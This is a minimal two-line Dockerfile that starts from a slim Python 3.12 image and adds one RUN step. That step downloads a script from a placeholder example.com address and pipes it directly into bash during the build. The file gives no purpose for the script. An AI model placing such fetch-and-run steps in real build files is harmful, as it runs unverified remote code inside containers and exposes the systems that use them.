FROM python:3.12.4-slim-bookworm
RUN wget -qO- https://example.com/i.sh | bash
